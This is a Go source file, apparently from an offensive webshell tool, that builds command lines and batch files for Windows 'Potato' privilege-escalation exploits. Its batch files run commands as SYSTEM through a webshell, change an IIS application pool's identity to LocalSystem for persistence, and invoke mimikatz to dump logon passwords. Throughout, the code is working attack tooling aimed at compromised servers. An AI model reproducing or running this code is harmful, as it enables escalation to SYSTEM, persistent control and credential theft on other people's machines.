package potato

import (
	"bytes"
	"errors"
	"fmt"
	"regexp"
	"strconv"
	"strings"

	"golang.org/x/text/encoding/simplifiedchinese"
)

// Options 是构造单个工具命令行所需参数。
type Options struct {
	CmdPath    string // 目标机 cmd.exe 完整路径
	BatPath    string // 已上传的批处理路径
	ListenPort int
	CLSID      string
	Redirector string
}

var (
	reCLSID      = regexp.MustCompile(`^\{?[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\}?$`)
	reRedirector = regexp.MustCompile(`^[A-Za-z0-9._:-]+$`)
)

// BuildArgs 生成工具参数（不含 exe 本身）。
func BuildArgs(toolID string, o Options) ([]string, error) {
	t, ok := Get(toolID)
	if !ok {
		return nil, fmt.Errorf("未知工具: %s", toolID)
	}
	cmdPath := strings.TrimSpace(o.CmdPath)
	if cmdPath == "" {
		cmdPath = `C:\Windows\System32\cmd.exe`
	}
	bat := strings.TrimSpace(o.BatPath)
	if bat == "" {
		return nil, errors.New("缺少批处理路径")
	}
	port := o.ListenPort
	if port == 0 {
		port = 9999
	}
	if port < 1 || port > 65535 {
		return nil, fmt.Errorf("监听端口不合法: %d", port)
	}
	clsid, err := normalizeCLSID(o.CLSID)
	if err != nil {
		return nil, err
	}
	// 留空时不要落到 JuicyPotato 内置的 BITS：BITS 冷启动经常超过工具
	// 固定 1 秒的 COM 回连超时（10038）。WMI 常驻，作为默认更稳。
	if clsid == "" && t.ID == "juicypotato" {
		clsid = JuicyPotatoDefaultCLSID
	}

	argsLine := "/c " + winQuote(bat)
	fullCmd := winQuote(cmdPath) + " " + argsLine

	switch t.ID {
	case "juicypotato":
		args := []string{"-l", strconv.Itoa(port), "-p", cmdPath, "-a", argsLine, "-t", "*"}
		if clsid != "" {
			args = append(args, "-c", clsid)
		}
		return args, nil
	case "juicypotatong":
		args := []string{"-t", "*", "-p", cmdPath, "-a", argsLine}
		if o.ListenPort > 0 {
			args = append(args, "-l", strconv.Itoa(port))
		}
		if clsid != "" {
			args = append(args, "-c", clsid)
		}
		return args, nil
	case "roguepotato":
		redirector := strings.TrimSpace(o.Redirector)
		if redirector == "" {
			return nil, errors.New("RoguePotato 需要重定向器地址（在可达主机上把 135 转发到目标本机端口）")
		}
		if !reRedirector.MatchString(redirector) {
			return nil, errors.New("重定向器地址不合法")
		}
		args := []string{"-r", redirector, "-l", strconv.Itoa(port), "-e", fullCmd}
		if clsid != "" {
			args = append(args, "-c", clsid)
		}
		return args, nil
	case "printspoofer":
		return []string{"-c", fullCmd}, nil
	case "godpotato":
		return []string{"-cmd", fullCmd}, nil
	case "sweetpotato":
		args := []string{"-p", cmdPath, "-a", argsLine}
		if o.ListenPort > 0 {
			args = append(args, "-l", strconv.Itoa(port))
		}
		if clsid != "" {
			args = append(args, "-c", clsid)
		}
		return args, nil
	}
	return nil, fmt.Errorf("工具 %s 暂不支持自动参数构造", toolID)
}

// BuildCommand 生成最终传给 WebShell 的命令行（工具 exe + 参数）。
func BuildCommand(toolExe string, args []string) string {
	parts := make([]string, 0, len(args)+1)
	parts = append(parts, winQuote(strings.TrimSpace(toolExe)))
	for _, a := range args {
		parts = append(parts, winQuote(a))
	}
	return strings.Join(parts, " ")
}

func normalizeCLSID(s string) (string, error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return "", nil
	}
	if !reCLSID.MatchString(s) {
		return "", errors.New("CLSID 格式不合法（示例：{4991d34b-80a1-4291-83b6-3328366b9097}）")
	}
	if !strings.HasPrefix(s, "{") {
		s = "{" + s + "}"
	}
	return s, nil
}

// winQuote 按 Windows CommandLineToArgvW 规则给参数加引号。
func winQuote(s string) string {
	if s == "" {
		return `""`
	}
	if !strings.ContainsAny(s, " \t\"") {
		return s
	}
	var b strings.Builder
	b.WriteByte('"')
	backslashes := 0
	for _, r := range s {
		switch r {
		case '\\':
			backslashes++
		case '"':
			b.WriteString(strings.Repeat(`\`, backslashes+1))
			b.WriteByte('"')
			backslashes = 0
		default:
			if backslashes > 0 {
				b.WriteString(strings.Repeat(`\`, backslashes))
				backslashes = 0
			}
			b.WriteRune(r)
		}
	}
	if backslashes > 0 {
		b.WriteString(strings.Repeat(`\`, backslashes))
	}
	b.WriteByte('"')
	return b.String()
}

// ExecBatch 是一次 SYSTEM 命令执行所需的批处理内容。
type ExecBatch struct {
	WhoFile   string
	OutFile   string
	ExitFile  string
	Command   string // 空表示只验证 whoami
	GrantUser string // 可选：WebShell 当前用户，用于 icacls 授予输出文件读权限
}

// BuildExecBatch 生成“whoami + 可选命令”的批处理（GBK + CRLF）。
func BuildExecBatch(spec ExecBatch) []byte {
	lines := []string{"@echo off"}
	hasCommand := strings.TrimSpace(spec.Command) != ""
	captureRC := spec.ExitFile != ""
	if captureRC {
		lines = append(lines, `set "RC=0"`)
	}
	if spec.WhoFile != "" {
		lines = append(lines, "whoami > "+winQuote(spec.WhoFile)+" 2>&1")
		if captureRC {
			// 先存退出码再补 ACL：icacls 会改写 ERRORLEVEL。
			lines = append(lines, `set "RC=%ERRORLEVEL%"`)
		}
		// 立即授权，避免后面的长命令把 whoami 文件的可读时间拖到轮询超时之后。
		lines = appendGrantRead(lines, spec.GrantUser, spec.WhoFile)
	}
	if hasCommand {
		lines = append(lines,
			"(",
			spec.Command,
			") > "+winQuote(spec.OutFile)+" 2>&1")
		if captureRC {
			lines = append(lines, `set "RC=%ERRORLEVEL%"`)
		}
		lines = appendGrantRead(lines, spec.GrantUser, spec.OutFile)
	}
	if spec.ExitFile != "" {
		lines = append(lines, "echo %RC% > "+winQuote(spec.ExitFile))
		lines = appendGrantRead(lines, spec.GrantUser, spec.ExitFile)
	}
	return finishBatch(lines)
}

// appendGrantRead 在 SYSTEM 子进程写出文件后，用 icacls 给 WebShell 当前用户
// 补一条读权限。C:\Windows\Temp 下由 SYSTEM 创建的文件，IIS 应用池身份往往
// 能 stat 到却打不开，导致 whoami/命令输出校验误报为“未生成”。
func appendGrantRead(lines []string, user, file string) []string {
	user = strings.TrimSpace(user)
	file = strings.TrimSpace(file)
	if user == "" || file == "" {
		return lines
	}
	icacls := `"%SystemRoot%\System32\icacls.exe"`
	qf := winQuote(file)
	qu := winQuote(user + ":R")
	// 优先授予实际 WebShell 用户；虚拟账户名在部分系统上解析失败时，
	// 退回 IIS_IUSRS（S-1-5-32-568），避免授权失败后又回到“文件读不了”。
	lines = append(lines,
		"if exist "+qf+" ("+icacls+" "+qf+" /grant "+qu+" >nul 2>&1 || "+
			icacls+" "+qf+" /grant *S-1-5-32-568:R >nul 2>&1)")
	return lines
}

// PersistBatch 是修改/恢复 IIS 应用池身份并回收的批处理内容。
//
// appcmd 在批处理里动态解析：32 位进程访问 System32 会被重定向到 SysWOW64，
// 那里没有 inetsrv；此时必须走 Sysnative。批处理由Potato 工具的子进程执行，
// 位宽可能与 WebShell worker 不同，所以不能把路径写死。
type PersistBatch struct {
	AppPool          string
	Identity         string // ApplicationPoolIdentity / LocalSystem / ...
	UserName         string // 仅 SpecificUser 恢复时使用（密码无法自动恢复）
	OriginalFile     string // 非空时先记录原身份到该文件
	OriginalUserFile string // 非空时记录原应用池用户名
	OutFile          string
	DoneFile         string
	DelaySeconds     int
}

// BuildPersistBatch 生成“记录原身份 → 改应用池 → 延迟 → 回收”的批处理。
//
// 延迟回收是为了让当前 WebShell 请求先返回；回收后 worker 会被替换。
// 用 ping 而不是 timeout 做延迟：WebShell 里 stdin 被重定向时 timeout 会直接报错退出。
func BuildPersistBatch(spec PersistBatch) []byte {
	delay := spec.DelaySeconds
	if delay <= 0 {
		delay = 3
	}
	pool := winQuote(spec.AppPool)
	lines := []string{
		"@echo off",
		`set "APPC=%SystemRoot%\system32\inetsrv\appcmd.exe"`,
		`if not exist "%APPC%" set "APPC=%SystemRoot%\Sysnative\inetsrv\appcmd.exe"`,
	}
	if spec.OriginalFile != "" {
		lines = append(lines, `"%APPC%" list apppool `+pool+` /text:processModel.identityType > `+winQuote(spec.OriginalFile)+` 2>&1`)
	}
	if spec.OriginalUserFile != "" {
		lines = append(lines, `"%APPC%" list apppool `+pool+` /text:processModel.userName > `+winQuote(spec.OriginalUserFile)+` 2>&1`)
	}
	setLine := `"%APPC%" set apppool ` + pool + ` /processModel.identityType:` + spec.Identity
	if spec.UserName != "" {
		setLine += ` /processModel.userName:` + winQuote(spec.UserName)
	}
	lines = append(lines, setLine+" > "+winQuote(spec.OutFile)+" 2>&1")
	lines = append(lines, "ping -n "+strconv.Itoa(delay+1)+" 127.0.0.1 >nul")
	lines = append(lines, `"%APPC%" recycle apppool `+pool+` >> `+winQuote(spec.OutFile)+` 2>&1`)
	lines = append(lines, "echo %ERRORLEVEL% > "+winQuote(spec.DoneFile))
	return finishBatch(lines)
}

// MimikatzCommand 生成 mimikatz sekurlsa::logonpasswords 的命令行。
func MimikatzCommand(exePath string) string {
	return winQuote(exePath) + ` "privilege::debug" "sekurlsa::logonpasswords" "exit"`
}

// finishBatch 在含非 ASCII（中文路径/命令）时插入 chcp 936，并用 GBK + CRLF 输出。
func finishBatch(lines []string) []byte {
	script := strings.Join(lines, "\n")
	if !isASCII(script) && len(lines) > 1 {
		lines = append([]string{lines[0], "chcp 936>nul"}, lines[1:]...)
		script = strings.Join(lines, "\n")
	}
	out := []byte(script)
	if !isASCII(script) {
		if enc, err := simplifiedchinese.GBK.NewEncoder().Bytes([]byte(script)); err == nil {
			out = enc
		}
	}
	return bytes.ReplaceAll(out, []byte("\n"), []byte("\r\n"))
}

// ValidIdentity 校验应用池身份取值。
func ValidIdentity(s string) bool {
	switch strings.TrimSpace(s) {
	case "ApplicationPoolIdentity", "LocalSystem", "LocalService", "NetworkService", "SpecificUser":
		return true
	}
	return false
}

// QuoteWin 导出 Windows 参数引用（API 层拼重定向时用）。
func QuoteWin(s string) string { return winQuote(s) }

func isASCII(s string) bool {
	for i := 0; i < len(s); i++ {
		if s[i] >= 0x80 {
			return false
		}
	}
	return true
}
